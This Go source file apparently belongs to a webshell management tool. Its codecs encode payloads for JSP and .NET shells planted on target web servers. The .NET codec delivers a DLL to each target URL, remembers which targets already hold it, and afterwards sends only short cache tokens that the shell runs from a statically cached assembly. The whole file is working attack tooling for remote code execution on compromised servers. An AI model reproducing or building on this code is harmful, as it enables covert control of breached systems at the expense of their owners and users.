package encryptor

import (
	"encoding/base64"
	"strings"
	"sync"

	"aspartame/internal/engine/jpsexec"
)

// jspExecCodec 是 JSP 预编译执行器池协议：请求是表单（e=引擎类、p=ASEX 载荷），
// 响应是引擎返回的明文输出（ResponseDecoding=none）。
type jspExecCodec struct{}

func (c *jspExecCodec) Encode(data string, _ Options) (string, *State, error) {
	return jpsexec.EncodeRequest(data), nil, nil
}

func (c *jspExecCodec) Decode(data string, _ *State) (string, error) { return data, nil }

// dotnetBodyCodec 是 .NET EVAL 的无参 body 协议：整段 body 只有一段
// base64 容器，没有任何 e/p 表单参数；ASMX 仍是 SOAP 信封，但 <pass> 里
// 只放这一个容器串。
//
// 程序集缓存：首次（或 ForceFull）发全量容器（24KB DLL + slim ASEX，
// base64 后 ~32KB）并记住该目标已下发；之后同一目标只发几百字符的缓存
// 令牌（'C'|dllHash|hex(slim ASEX)），壳端用静态缓存的 Assembly 执行。
// AppDomain 回收后壳回 NEED_DLL 哨兵，dispatcher 据此强制补发全量。
type dotnetBodyCodec struct {
	mu   sync.Mutex
	seen map[string]bool // key = lang + "\x00" + URL（目标已收到全量）
}

func (c *dotnetBodyCodec) Encode(data string, opts Options) (string, *State, error) {
	key := strings.ToLower(strings.TrimSpace(opts.Language)) + "\x00" + strings.TrimSpace(opts.URL)
	c.mu.Lock()
	sent := c.seen != nil && c.seen[key]
	c.mu.Unlock()

	if !opts.ForceFull && sent {
		if body, err := jpsexec.CachedBodyNet(data); err == nil {
			return body, nil, nil
		}
	}

	body, err := jpsexec.BodyContainerNet(data)
	if err != nil {
		// 非 ASEX 载荷兜底：仍发同格式全量容器（原样 armor），不改变失败语义。
		body = base64.StdEncoding.EncodeToString(jpsexec.TunnelPayloadNet(data))
	}
	c.mu.Lock()
	if c.seen == nil {
		c.seen = map[string]bool{}
	}
	c.seen[key] = true
	c.mu.Unlock()
	return body, nil, nil
}

func (c *dotnetBodyCodec) Decode(data string, _ *State) (string, error) { return data, nil }
